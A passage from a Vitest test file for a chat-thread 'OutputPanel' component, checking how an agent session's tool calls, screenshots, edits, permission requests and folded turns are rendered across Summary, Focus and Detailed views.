    const dialog = await screen.findByRole('dialog');
    expect(within(dialog).getByTestId('lightbox-position')).toHaveTextContent('1 of 2');
    await fireEvent.keyDown(dialog, { key: 'ArrowRight' });
    expect(dialog.querySelector('img')).toHaveAttribute('src', `grove-attachment://image/${SID}/${SHOT.file}`);
  });

  it('keeps a screenshot a tool returned in Focus, without the tool call', async () => {
    messageStore.messagesBySession = {
      [SID]: [
        { kind: 'tool_call', id: 't1', toolName: 'mcp__playwright__browser_take_screenshot', toolInput: {}, toolUseId: 'tu1', uuid: 'u1', pending: false, images: [SHOT] },
        { kind: 'tool_call', id: 't2', toolName: 'Grep', toolInput: { pattern: 'needle' }, toolUseId: 'tu2', uuid: 'u2', pending: false },
      ],
    };
    messageStore.setViewMode(SID, 'focus');
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();

    expect(container.querySelector('[data-msg-id="t1"] img')).toHaveAttribute('src', `grove-attachment://image/${SID}/${SHOT.file}`);
    expect(container.querySelector('[data-msg-id="t1"]')!.textContent).not.toContain('browser_take_screenshot');
    expect(container.querySelector('[data-msg-id="t2"]')).toBeNull();
  });

  it("shows a subagent's screenshots under its line in the thread", async () => {
    messageStore.messagesBySession = {
      [SID]: [
        { kind: 'tool_call', id: 'a1', toolName: 'Agent', toolInput: { description: 'Check the UI', subagent_type: 'general-purpose' }, toolUseId: 'tu-agent', uuid: 'u1', pending: false, result: 'Looks fine' },
        { kind: 'tool_call', id: 's1', toolName: 'mcp__playwright__browser_take_screenshot', toolInput: {}, toolUseId: 'tu-sub', uuid: 'u2', pending: false, images: [SHOT], parentToolUseId: 'tu-agent' },
      ],
    };
    messageStore.setViewMode(SID, 'summary');
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();

    expect(container.querySelector('[data-msg-id="a1"] img')).toHaveAttribute('src', `grove-attachment://image/${SID}/${SHOT.file}`);
  });

  it('shows an image file the agent wrote under the Write, but not one it deleted or moved', async () => {
    messageStore.messagesBySession = {
      [SID]: [
        { kind: 'tool_call', id: 'w1', toolName: 'Write', toolInput: { file_path: 'chart.svg', content: '<svg/>' }, toolUseId: 'tu1', uuid: 'u1', pending: false },
        { kind: 'tool_call', id: 'd1', toolName: 'delete', toolInput: {}, toolView: { kind: 'edit', path: 'assets/logo.png' }, toolUseId: 'tu2', uuid: 'u2', pending: false },
      ],
    };
    messageStore.setViewMode(SID, 'detailed');
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();

    expect(container.querySelector('[data-msg-id="w1"] img')).toHaveAttribute('src', `grove-attachment://worktree/${SID}/chart.svg`);
    expect(container.querySelector('[data-msg-id="d1"] img')).toBeNull();
  });

  it("leaves out a written image's preview when it won't load", async () => {
    messageStore.messagesBySession = {
      [SID]: [{ kind: 'tool_call', id: 'w1', toolName: 'Write', toolInput: { file_path: '/tmp/chart.svg', content: '<svg/>' }, toolUseId: 'tu1', uuid: 'u1', pending: false }],
    };
    messageStore.setViewMode(SID, 'detailed');
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();

    await fireEvent.error(container.querySelector('[data-msg-id="w1"] img')!);
    expect(container.querySelector('[data-msg-id="w1"] img')).toBeNull();
    expect(container.querySelector('[data-msg-id="w1"]')!.textContent).not.toContain('Image not available');
  });

  it('lists the files a turn made in every view', async () => {
    messageStore.messagesBySession = {
      [SID]: [{ kind: 'files_made', id: 'f1', files: [{ path: 'shots/home.png', kind: 'image', size: 70, image: SHOT }, { path: 'report.pdf', kind: 'pdf', size: 9 }] }],
    };
    for (const mode of ['detailed', 'summary', 'focus'] as const) {
      messageStore.setViewMode(SID, mode);
      const { container, unmount } = render(OutputPanel, { sessionId: SID });
      await tick();
      expect(container.querySelector('[data-msg-id="f1"]')!.textContent).toContain('report.pdf');
      unmount();
    }
  });
});

describe('OutputPanel: an edit in the thread', () => {
  afterEach(() => {
    // What the events below leave behind: the turn as running, and its activity.
    messageStore.isRunning = {};
    messageStore.activityBySession = {};
    messageStore.streamingText = {};
  });

  it("isn't diffed again as the turns after it come in", async () => {
    store.activeSessionId = SID;
    const edit: ChatMessage = { kind: 'tool_call', id: 'e1', toolName: 'Edit', toolInput: { file_path: 'a.ts', old_string: 'let a = 1;', new_string: 'let a = 2;' }, toolUseId: 'tu-e1', uuid: 'a1', pending: false, result: 'ok' };
    messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'go' }, edit] };
    messageStore.setViewMode(SID, 'detailed');
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();
    expect(container).toHaveTextContent('let a = 2;');
    vi.mocked(createPatch).mockClear();

    // Each of these used to rebuild every row, and every edit's diff with it.
    messageStore.ingestEvent(SID, { type: 'assistant_text', text: 'Now the tests', uuid: 'a2' });
    await tick();
    messageStore.ingestEvent(SID, { type: 'assistant_tool_use', toolName: 'Read', toolInput: { file_path: 'b.ts' }, toolUseId: 'tu-r1', uuid: 'a3' });
    await tick();
    messageStore.ingestEvent(SID, { type: 'tool_result', toolUseId: 'tu-r1', content: 'contents' });
    await tick();

    expect(container).toHaveTextContent('Now the tests');
    expect(createPatch).not.toHaveBeenCalled();
  });
});

describe('OutputPanel: turns in Summary', () => {
  const prompt = (id: string, text = `prompt ${id}`): ChatMessage => ({ kind: 'user', id, text, uuid: `uu-${id}` });
  const reply = (id: string): ChatMessage => ({ kind: 'text', id, text: `answer ${id}`, uuid: `ua-${id}` });
  const done = (id: string): ChatMessage => ({ kind: 'result', id, subtype: 'success', isError: false, durationMs: 41_000 });
  const bash = (id: string, command: string, isError = false): ChatMessage => ({
    kind: 'tool_call', id, toolName: 'Bash', toolInput: { command }, toolUseId: `tu-${id}`, uuid: '', pending: false,
    result: isError ? 'FAIL' : 'PASS', ...(isError ? { isError: true } : {}),
  });

  beforeEach(() => {
    store.activeSessionId = SID;
    messageStore.setViewMode(SID, 'summary');
  });
  afterEach(() => {
    messageStore.isRunning = {};
    messageStore.viewModeBySession = {};
    messageStore.activityBySession = {};
    messageStore.streamingText = {};
    messageStore.pendingJumpBySession = {};
    messageStore.activeTabBySession = {};
    Reflect.deleteProperty(Element.prototype, 'scrollIntoView');
    vi.restoreAllMocks();
  });

  it('starts every turn open, and folds one to a line from its prompt', async () => {
    messageStore.messagesBySession = {
      [SID]: [prompt('u1', 'first\nsecond line'), reply('a1'), done('r1'), prompt('u2'), reply('a2'), done('r2'), prompt('u3'), reply('a3'), done('r3')],
    };
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();

    for (const id of ['a1', 'a2', 'a3']) expect(container.querySelector(`[data-msg-id="${id}"]`)).not.toBeNull();

    const first = container.querySelector('[data-turn="u1"]') as HTMLElement;
    await fireEvent.click(within(first).getByRole('button', { name: 'Fold this turn' }));
    expect(first.querySelector('[data-msg-id="a1"]')).toBeNull();
    const line = within(first).getByRole('button', { name: /first/ });
    expect(line).toHaveTextContent('41s');
    expect(line).not.toHaveTextContent('second line');

    // And opens again from its line.
    await fireEvent.click(line);
    expect(first.querySelector('[data-msg-id="a1"]')).not.toBeNull();
  });

  it("goes to a turn's answer when a jump lands on how it ended, in Summary and in Focus", async () => {
    Element.prototype.scrollIntoView = vi.fn();
    messageStore.messagesBySession = {
      [SID]: [prompt('u1'), reply('a1'), done('r1'), prompt('u2'), reply('a2'), done('r2'), prompt('u3'), reply('a3'), done('r3')],
    };
    vi.spyOn(messageStore, 'loadOlderUntil').mockResolvedValue();
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('r1');
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();

    messageStore.requestJump(SID, { eventIndex: 2, uuid: null, bookmarkId: 'A' });
    await vi.waitFor(() => expect(Element.prototype.scrollIntoView).toHaveBeenCalled());
    expect(messageStore.getViewMode(SID)).toBe('summary');
    expect(vi.mocked(Element.prototype.scrollIntoView).mock.contexts[0]).toBe(container.querySelector('[data-msg-id="a1"]'));

    // Focus draws rows and hides that result too: the answer, still in Focus.
    messageStore.setViewMode(SID, 'focus');
    await tick();
    vi.mocked(Element.prototype.scrollIntoView).mockClear();
    messageStore.requestJump(SID, { eventIndex: 2, uuid: null, bookmarkId: 'B' });
    await vi.waitFor(() => expect(Element.prototype.scrollIntoView).toHaveBeenCalled());
    expect(messageStore.getViewMode(SID)).toBe('focus');
    expect(vi.mocked(Element.prototype.scrollIntoView).mock.contexts[0]).toBe(container.querySelector('[data-msg-id="a1"]'));
  });

  it('draws what came while hidden in its own turn while the rest joins, not in the turn before', async () => {
    const answers = Array.from({ length: 12 }, (_, i) => reply(`t${i}`));
    messageStore.messagesBySession = { [SID]: [prompt('u1'), reply('a1'), done('r1')] };
    const { container } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(container.querySelector('[data-msg-id="a1"]')).not.toBeNull());
    store.activeSessionId = 'another';
    await tick();
    messageStore.messagesBySession = { [SID]: [prompt('u1'), reply('a1'), done('r1'), prompt('u2'), reply('a2'), done('r2'), prompt('u3'), ...answers] };
    await tick();

    store.activeSessionId = SID;
    await tick();

    // The newest ten draw first, without the turn they're in.
    expect(container.querySelector('[data-msg-id="t11"]')).not.toBeNull();
    expect(container.querySelector('[data-turn="u1"] [data-msg-id="t11"]')).toBeNull();
    await vi.waitFor(() => expect(container.querySelector('[data-turn="u3"] [data-msg-id="t11"]')).not.toBeNull());
  });

  it("keeps a running turn's steps folded and says what it waits on, with a timer", async () => {
    // The clock stands still, so the timer reads the same however long the render takes.
    vi.useFakeTimers({ toFake: ['Date'] });
    onTestFinished(() => { vi.useRealTimers(); });
    messageStore.messagesBySession = {
      [SID]: [
        prompt('u1'), reply('a1'), done('r1'),
        { ...prompt('u2'), sentAt: Date.now() - 64_000 } as ChatMessage, bash('b1', 'ls'),
        { kind: 'permission', id: 'p1', requestId: 'rq', toolName: 'Bash', toolInput: { command: 'npm run migrate' }, toolUseId: 'tu-p', resolved: false },
      ],
    };
    messageStore.setIsRunning(SID, true);
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();

    const live = container.querySelector('[data-turn="u2"]') as HTMLElement;
    const summary = within(live).getByRole('button', { name: /Waiting for you/ });
    expect(summary).toHaveTextContent('1m 4s');
    expect(summary).toHaveAttribute('aria-expanded', 'false');
    // Worded as the sidebar words it.
    expect(live).toHaveTextContent('Wants to run a command: npm run migrate');
    expect(live.querySelector('[data-msg-id="b1"]')).toBeNull();
    expect(live.querySelector('[data-msg-id="p1"]')).not.toBeNull();
    // A running turn can't be folded away.
    expect(within(live).queryByRole('button', { name: 'Fold this turn' })).toBeNull();

    await fireEvent.click(summary);
    expect(live.querySelector('[data-msg-id="b1"]')).not.toBeNull();
  });

  it('puts what the agent wrote above the request it waits on, and back at the bottom after', async () => {
    const ask = { kind: 'permission', id: 'p1', requestId: 'rq', toolName: 'Bash', toolInput: { command: 'npm run migrate' }, toolUseId: 'tu-p', resolved: false } as ChatMessage;
    messageStore.messagesBySession = { [SID]: [prompt('u1'), reply('a1'), bash('b1', 'ls'), reply('a2'), ask] };
    messageStore.setIsRunning(SID, true);
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();
    const shownIds = () => [...container.querySelectorAll('[data-turn="u1"] [data-msg-id]')].map((el) => el.getAttribute('data-msg-id'));

    // The buttons come last, where the thread is scrolled to.
    expect(shownIds()).toEqual(['u1', 'a2', 'p1']);

    // Answered: the request folds with the steps, and the text is in its slot.
    messageStore.messagesBySession = { [SID]: [prompt('u1'), reply('a1'), bash('b1', 'ls'), reply('a2'), { ...ask, resolved: true, decision: 'allow' } as ChatMessage] };
    await tick();
    expect(shownIds()).toEqual(['u1', 'a2']);
  });

  it('leaves the steps the reader opened while a turn ran open once it ends', async () => {
    messageStore.messagesBySession = { [SID]: [prompt('u1'), bash('b1', 'ls')] };
    messageStore.setIsRunning(SID, true);
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();
    const turn = container.querySelector('[data-turn="u1"]') as HTMLElement;
    await fireEvent.click(within(turn).getByRole('button', { name: /Working/ }));
    expect(turn.querySelector('[data-msg-id="b1"]')).not.toBeNull();

    messageStore.messagesBySession = { [SID]: [prompt('u1'), bash('b1', 'ls'), reply('a1'), done('r1')] };
    messageStore.setIsRunning(SID, false);
    await tick();
    expect(within(turn).getByRole('button', { name: /Worked/ })).toHaveAttribute('aria-expanded', 'true');
    expect(turn.querySelector('[data-msg-id="b1"]')).not.toBeNull();
  });

  it('keeps the steps the reader opened in the rest of a turn once the messages held back join it', async () => {
    // Older batches wait until the test lets them draw.
    const frames: FrameRequestCallback[] = [];
    vi.spyOn(window, 'requestAnimationFrame').mockImplementation((cb) => frames.push(cb));
    vi.spyOn(window, 'cancelAnimationFrame').mockImplementation(() => {});
    const steps = Array.from({ length: 30 }, (_, i) => bash(`b${i}`, `step ${i}`));
    messageStore.messagesBySession = { [SID]: [prompt('u1'), steps[0]] };
    const { container } = render(OutputPanel, { sessionId: SID });
    store.activeSessionId = 'another';
    await tick();
    messageStore.messagesBySession = { [SID]: [prompt('u1'), ...steps, reply('a1'), done('r1')] };
    store.activeSessionId = SID;
    await tick();

    // Back at the thread, the newest ten draw first: the rest of the turn.
    const part = container.querySelector('[data-turn^="continued:"]') as HTMLElement;
    await fireEvent.click(within(part).getByRole('button', { name: /Worked/ }));
    expect(container.querySelector('[data-msg-id="b29"]')).not.toBeNull();

    await vi.waitFor(async () => {
      for (const frame of frames.splice(0)) frame(performance.now());
      await tick();
      expect(container.querySelector('[data-turn^="continued:"]')).toBeNull();
    });
    const whole = container.querySelector('[data-turn="u1"]') as HTMLElement;
    expect(within(whole).getByRole('button', { name: /Worked/ })).toHaveAttribute('aria-expanded', 'true');
    expect(whole.querySelector('[data-msg-id="b0"]')).not.toBeNull();
  });

  it('keeps a long turn under way in one piece as it goes on', async () => {
    const steps = (n: number) => Array.from({ length: n }, (_, i) => bash(`b${i}`, `step ${i}`));
    messageStore.messagesBySession = { [SID]: [prompt('u1'), ...steps(48)] };
    messageStore.setIsRunning(SID, true);
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();
    const turn = container.querySelector('[data-turn="u1"]');
    expect(turn).not.toBeNull();

    // Past the fifty messages the view draws.
    for (const n of [49, 50, 51, 60]) {
      messageStore.messagesBySession = { [SID]: [prompt('u1'), ...steps(n)] };
      await tick();
      expect(container.querySelector('[data-turn]')).toBe(turn);
      expect(container.querySelector('[data-msg-id="u1"]')).not.toBeNull();
    }
    expect(within(turn as HTMLElement).getByTitle(/60 commands/)).toBeInTheDocument();
  });

  it('draws a turn whole, however long, with what all its steps came to', async () => {
    const steps = Array.from({ length: 120 }, (_, i) => bash(`b${i}`, `step ${i}`, i === 0));
    messageStore.messagesBySession = { [SID]: [prompt('u0'), reply('a0'), done('r0'), prompt('u1'), ...steps, reply('a1'), done('r1')] };
    const { container, getByRole } = render(OutputPanel, { sessionId: SID });
    await tick();

    const turn = container.querySelector('[data-turn]') as HTMLElement;
    expect(turn.dataset.turn).toBe('u1');
    expect(within(turn).getByTitle('120 commands, 1 failed')).toBeInTheDocument();
    // Only what is above it is left to load.
    await fireEvent.click(getByRole('button', { name: /Load 3 older messages/ }));
    await tick();
    expect(container.querySelector('[data-turn]')).toHaveAttribute('data-turn', 'u0');
  });

  it('says what a running turn is doing under its summary line', async () => {
    messageStore.messagesBySession = { [SID]: [prompt('u1'), bash('b1', 'ls')] };
    messageStore.setIsRunning(SID, true);
    messageStore.activityBySession = { [SID]: { activity: 'tool_starting', toolName: 'Bash', toolSummary: 'npm test' } };
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();

    const live = container.querySelector('[data-turn="u1"]') as HTMLElement;
    expect(live).toHaveTextContent('Running Bash npm test');
    // Once, in the turn: not again under the thread.
    expect(container.textContent!.split('Running Bash').length - 1).toBe(1);
  });

  it("keeps a running turn's newest note in view, replaced as the next comes, not shown and then folded", async () => {
    const note = (id: string, text: string): ChatMessage => ({ kind: 'text', id, text, uuid: `u-${id}` });
    messageStore.messagesBySession = { [SID]: [prompt('u1'), note('n1', 'Let me check the config')] };
    messageStore.setIsRunning(SID, true);
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();
    expect(container.querySelector('[data-msg-id="n1"]')).toHaveTextContent('Let me check the config');

    // A tool call after it makes it a note: it stays where it was.
    messageStore.messagesBySession = { [SID]: [prompt('u1'), note('n1', 'Let me check the config'), bash('b1', 'cat config.json')] };
    await tick();
    expect(container.querySelector('[data-msg-id="n1"]')).not.toBeNull();
    expect(container.querySelector('[data-msg-id="b1"]')).toBeNull();

    // The next note takes its place.
    messageStore.messagesBySession = { [SID]: [prompt('u1'), note('n1', 'Let me check the config'), bash('b1', 'cat config.json'), note('n2', 'Now the tests')] };
    await tick();
    expect(container.querySelector('[data-msg-id="n1"]')).toBeNull();
    expect(container.querySelector('[data-msg-id="n2"]')).toHaveTextContent('Now the tests');

    // The turn ends: the answer is in view; the earlier note folds with the steps.
    messageStore.messagesBySession = { [SID]: [prompt('u1'), note('n1', 'Let me check the config'), bash('b1', 'cat config.json'), note('n2', 'Fixed it'), done('r1')] };
    messageStore.setIsRunning(SID, false);
    await tick();
    expect(container.querySelector('[data-msg-id="n2"]')).toHaveTextContent('Fixed it');
    expect(container.querySelector('[data-msg-id="n1"]')).toBeNull();
  });

  it('keeps an answer where it is when the agent carries on after its turn ended, with the new work under it', async () => {
    const ended = [prompt('u1'), reply('n1'), bash('b1', 'ls'), reply('a1'), reply('a2'), done('r1')];
    messageStore.messagesBySession = { [SID]: ended };
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();
    const row = (id: string) => container.querySelector(`[data-msg-id="${id}"]`);
    const answer = row('a1');
    expect(answer).not.toBeNull();

    // A background task woke it: no prompt, so it's still this turn.
    messageStore.setIsRunning(SID, true);
    messageStore.activityBySession = { [SID]: { activity: 'tool_starting', toolName: 'Bash', toolSummary: 'npm test' } };
    await tick();
    expect(row('a1')).toBe(answer);
    expect(row('a2')).not.toBeNull();
    // What it does now is under the answer, where it carries on.
    const now = Array.from(container.querySelectorAll('[data-turn="u1"] *')).findLast((e) => e.textContent?.includes('Running Bash'))!;
    expect(row('a2')!.compareDocumentPosition(now) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();

    // Its new text takes one slot under them, as in any running turn.
    messageStore.messagesBySession = { [SID]: [...ended, reply('n2')] };
    await tick();
    expect(row('a1')).toBe(answer);
    expect(row('a2')!.compareDocumentPosition(row('n2')!) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    messageStore.messagesBySession = { [SID]: [...ended, reply('n2'), bash('b2', 'npm test'), reply('a3')] };
    await tick();
    expect(row('n2')).toBeNull();
    expect(row('a3')).not.toBeNull();

    messageStore.messagesBySession = { [SID]: [...ended, reply('n2'), bash('b2', 'npm test'), reply('a3'), done('r2')] };
    messageStore.setIsRunning(SID, false);
    await tick();
    expect(row('a1')).toBe(answer);
    for (const id of ['a2', 'a3']) expect(row(id)).not.toBeNull();
    for (const id of ['n1', 'n2']) expect(row(id)).toBeNull();
  });

  it("doesn't bring back an old note when the agent carries on after a turn with no answer", async () => {
    const ended = [prompt('u1'), reply('n1'), bash('b1', 'ls'), done('r1')];
    messageStore.messagesBySession = { [SID]: ended };
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();
    const row = (id: string) => container.querySelector(`[data-msg-id="${id}"]`);
    expect(row('n1')).toBeNull();

    messageStore.setIsRunning(SID, true);
    await tick();
    expect(row('n1')).toBeNull();
    messageStore.messagesBySession = { [SID]: [...ended, reply('n2')] };
    await tick();
    expect(row('n1')).toBeNull();
    expect(row('n2')).not.toBeNull();
  });

  it('leaves a folded turn open once the agent has carried on with it', async () => {
    const ended = [prompt('u1'), reply('a1'), done('r1')];
    messageStore.messagesBySession = { [SID]: ended };
    const { container, getByRole } = render(OutputPanel, { sessionId: SID });
    await tick();
    await fireEvent.click(getByRole('button', { name: 'Fold this turn' }));
    const row = (id: string) => container.querySelector(`[data-msg-id="${id}"]`);
    expect(row('a1')).toBeNull();

    messageStore.setIsRunning(SID, true);
    messageStore.messagesBySession = { [SID]: [...ended, reply('a2')] };
    await tick();
    messageStore.messagesBySession = { [SID]: [...ended, reply('a2'), done('r2')] };
    messageStore.setIsRunning(SID, false);
    await tick();
    expect(row('a2')).not.toBeNull();
    // It can be folded again.
    await fireEvent.click(getByRole('button', { name: 'Fold this turn' }));
    expect(row('a2')).toBeNull();
  });

  it('keeps the open steps of a turn that ended when the agent carries on with it', async () => {
    const steps = (from: string) => Array.from({ length: 8 }, (_, i) => bash(`${from}${i}`, `${from} ${i}`));
    const ended = [prompt('u1'), ...steps('b'), reply('a1'), done('r1')];
    messageStore.messagesBySession = { [SID]: ended };
    const { container, getByRole, getByTitle, queryByRole } = render(OutputPanel, { sessionId: SID });
    await tick();
    await fireEvent.click(getByTitle('Show the steps'));
    const row = (id: string) => container.querySelector(`[data-msg-id="${id}"]`);
    expect(row('b0')).not.toBeNull();

    messageStore.setIsRunning(SID, true);
    messageStore.messagesBySession = { [SID]: [...ended, ...steps('c')] };
    await tick();
    // Only the new ones are cut to the last few.
    for (const id of ['b0', 'b7', 'a1', 'c3', 'c7']) expect(row(id)).not.toBeNull();
    expect(row('c2')).toBeNull();
    const earlier = getByRole('button', { name: 'Show 3 earlier steps' });
    expect(row('a1')!.compareDocumentPosition(earlier) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    earlier.focus();
    await fireEvent.click(earlier);
    expect(queryByRole('button', { name: /earlier step/ })).toBeNull();
    // The keyboard goes to the first step it stood for.
    await vi.waitFor(() => expect(row('c0')!.contains(document.activeElement)).toBe(true));
  });

  it("shows an image the agent wrote while the turn's steps are folded", async () => {
    messageStore.messagesBySession = {
      [SID]: [prompt('u1'), { kind: 'tool_call', id: 'w1', toolName: 'Write', toolInput: { file_path: 'chart.svg', content: '<svg/>' }, toolUseId: 'tu-w1', uuid: '', pending: false, result: 'ok' }, reply('a1'), done('r1')],
    };
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();
    expect(container.querySelector('[data-msg-id="w1"] img')).toHaveAttribute('src', `grove-attachment://worktree/${SID}/chart.svg`);
  });

  it('draws the summary line as text, not a button, for a turn with no steps', async () => {
    messageStore.messagesBySession = { [SID]: [prompt('u1'), reply('a1'), done('r1')] };
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();
    const turn = container.querySelector('[data-turn="u1"]') as HTMLElement;
    expect(turn).toHaveTextContent('Worked 41s');
    expect(within(turn).queryByRole('button', { name: /Worked 41s/ })).toBeNull();
  });

  it("asks whether it's a plan when a turn has a cost and that isn't known yet", async () => {
    const refresh = vi.spyOn(usageStore, 'refresh').mockResolvedValue();
    messageStore.messagesBySession = { [SID]: [prompt('u1'), reply('a1'), { ...done('r1'), totalCostUsd: 0.41 } as ChatMessage] };
    render(OutputPanel, { sessionId: SID });
    await tick();
    expect(refresh).toHaveBeenCalledWith(SID);
  });

  it('links a command that failed to the run that passed, and says so in the strip', async () => {
    messageStore.messagesBySession = {
      [SID]: [prompt('u1'), bash('f1', 'npm test', true), bash('p1', 'npm test'), reply('a1'), done('r1')],
    };
    const { container, getByRole } = render(OutputPanel, { sessionId: SID });
    await tick();

    const strip = getByRole('button', { name: /Worked 41s/ });
    // In words for screen readers and the tooltip; shown as an icon, a
    // count and the failure.
    expect(strip).toHaveTextContent('2 commands, 1 failed, passed on retry');
    expect(strip.querySelector('[title="2 commands, 1 failed, passed on retry"]')).toHaveTextContent('2 (1 failed → passed)');
    expect(strip).toHaveAttribute('aria-expanded', 'false');

    await fireEvent.click(strip);
    Element.prototype.scrollIntoView = vi.fn();
    const passed = getByRole('button', { name: 'Passed on retry: show the run that passed' });
    expect(passed).toHaveTextContent('→ passed ↓');
    await fireEvent.click(passed);
    expect(Element.prototype.scrollIntoView).toHaveBeenCalledTimes(1);
    expect(container.querySelector('[data-msg-id="p1"] .ring-1')).not.toBeNull();
    expect(getByRole('button', { name: 'A retry of a run that failed: show that run' })).toHaveTextContent('← retry ↑');
  });

  it('draws each step on one line, with the whole step a click away', async () => {
    messageStore.messagesBySession = {
      [SID]: [
        prompt('u1'),
        { kind: 'tool_call', id: 'e1', toolName: 'Edit', toolInput: { file_path: 'a.ts', old_string: 'let a = 1;', new_string: 'let a = 2;' }, toolUseId: 'tu-e1', uuid: '', pending: false, result: 'ok' },
        bash('b1', 'npm test'),
        reply('a1'), done('r1'),
      ],
    };
    const { container, getByRole } = render(OutputPanel, { sessionId: SID });
    await tick();
    await fireEvent.click(getByRole('button', { name: /Worked 41s/ }));

    const editLine = container.querySelector('[data-msg-id="e1"]')!;
    // The kind of step is an icon, with its word as the tooltip.
    expect(within(editLine as HTMLElement).getByTitle('Edited')).toBeInTheDocument();
    expect(editLine).toHaveTextContent('a.ts');
    expect(editLine).toHaveTextContent('+1 −1');
    // The diff waits for a click.
    expect(editLine).not.toHaveTextContent('let a = 2;');
    await fireEvent.click(within(editLine as HTMLElement).getByRole('button', { name: /a\.ts/ }));
    expect(editLine).toHaveTextContent('let a = 2;');
    // Opened, it doesn't name the file again: the line already does.
    expect(editLine.textContent!.split('a.ts').length - 1).toBe(1);

    const runLine = container.querySelector('[data-msg-id="b1"]')!;
    expect(within(runLine as HTMLElement).getByTitle('Ran')).toBeInTheDocument();
    expect(runLine).toHaveTextContent('npm test');
    expect(runLine).not.toHaveTextContent('$');
    await fireEvent.click(within(runLine as HTMLElement).getByRole('button', { name: /npm test/ }));
    expect(runLine).toHaveTextContent('PASS');
    expect(runLine.textContent!.split('npm test').length - 1).toBe(1);
  });

  it('shows only the last five steps of a running turn when opened, and the rest on asking', async () => {
    const steps = Array.from({ length: 8 }, (_, i) => bash(`b${i}`, `step ${i}`));
    messageStore.messagesBySession = { [SID]: [prompt('u1'), ...steps] };
    messageStore.setIsRunning(SID, true);
    const { container, getByRole } = render(OutputPanel, { sessionId: SID });
    await tick();

    const drawnSteps = () => steps.filter((s) => container.querySelector(`[data-msg-id="${s.id}"]`)).map((s) => s.id);
    expect(drawnSteps()).toEqual([]);
    await fireEvent.click(getByRole('button', { name: /Working/ }));
    expect(drawnSteps()).toEqual(['b3', 'b4', 'b5', 'b6', 'b7']);
    await fireEvent.click(getByRole('button', { name: 'Show 3 earlier steps' }));
    expect(drawnSteps()).toHaveLength(8);
  });

  it("opens a folded turn and its steps to jump to a message in them", async () => {
    Element.prototype.scrollIntoView = vi.fn();
    messageStore.messagesBySession = {
      [SID]: [prompt('u1'), bash('b1', 'ls'), reply('a1'), done('r1'), prompt('u2'), reply('a2'), done('r2'), prompt('u3'), reply('a3'), done('r3')],
    };
    vi.spyOn(messageStore, 'loadOlderUntil').mockResolvedValue();
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('b1');
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();
    const first = container.querySelector('[data-turn="u1"]') as HTMLElement;
    await fireEvent.click(within(first).getByRole('button', { name: 'Fold this turn' }));
    expect(first.querySelector('[data-msg-id="a1"]')).toBeNull();
    expect(container.querySelector('[data-msg-id="b1"]')).toBeNull();

    messageStore.requestJump(SID, { eventIndex: 3, uuid: null, bookmarkId: 'B' });
    await vi.waitFor(() => expect(container.querySelector('[data-msg-id="b1"]')).not.toBeNull());
    expect(first.querySelector('[data-msg-id="a1"]')).not.toBeNull();
    // Still Summary: nothing had to switch views to find it.
    expect(messageStore.getViewMode(SID)).toBe('summary');
    await vi.waitFor(() => expect(Element.prototype.scrollIntoView).toHaveBeenCalled());
  });

  it('draws messages before the first prompt as rows, as Summary did', async () => {
    messageStore.messagesBySession = {
      [SID]: [{ kind: 'thinking', id: 't0', thinking: 'hmm' }, { kind: 'system', id: 's0', text: 'Connected' }, prompt('u1'), reply('a1')],
    };
    const { container } = render(OutputPanel, { sessionId: SID });
    await tick();

    expect(container.querySelector('[data-msg-id="t0"]')).toBeNull();
    expect(container.querySelector('[data-msg-id="s0"]')!.closest('[data-turn]')).toBeNull();
    expect(container.querySelector('[data-msg-id="a1"]')!.closest('[data-turn]')).toHaveAttribute('data-turn', 'u1');
  });
});

describe('OutputPanel: width by view', () => {
  afterEach(() => messageStore.setViewMode(SID, 'detailed'));

  it('reads in one centred column in Summary and Focus, and uses the width in Detailed', async () => {
    store.activeSessionId = SID;
    messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'Fix it' }] };
    messageStore.setViewMode(SID, 'summary');
    const { container } = render(OutputPanel, { sessionId: SID });
    const scroller = container.querySelector<HTMLElement>('[data-thread-width]')!;
    expect(scroller.dataset.threadWidth).toBe('column');
    expect(scroller).toHaveClass('thread-column');

    messageStore.setViewMode(SID, 'focus');
    await tick();
    expect(scroller.dataset.threadWidth).toBe('column');

    messageStore.setViewMode(SID, 'detailed');
    await tick();
    expect(scroller.dataset.threadWidth).toBe('wide');
    expect(scroller).toHaveClass('thread-wide');
    expect(scroller).not.toHaveClass('thread-column');
    // Still the scroller the rows sit in, so finding rows by it holds.
    expect(scroller).toHaveClass('overflow-y-auto');
  });
});

describe('OutputPanel: comments and bookmarks on passages', () => {
  const painted = new Map<string, { ranges: Range[] }>();

  beforeEach(() => {
    store.activeSessionId = SID;
    messageStore.messagesBySession = { [SID]: [{ kind: 'text', id: 'm1', text: 'Use Redis? Which port?', uuid: 'u1' }] };
    threadCommentStore.clear(SID);
    painted.clear();
    vi.stubGlobal('Highlight', class { priority = 0; ranges: Range[]; constructor(...r: Range[]) { this.ranges = r; } });
    vi.stubGlobal('CSS', { highlights: painted, escape: (s: string) => s });
    // jsdom has no layout: every range is a line at the top of the thread.
    const rect = { left: 10, top: 20, bottom: 36, right: 200, width: 190, height: 16, x: 10, y: 20, toJSON: () => ({}) } as DOMRect;
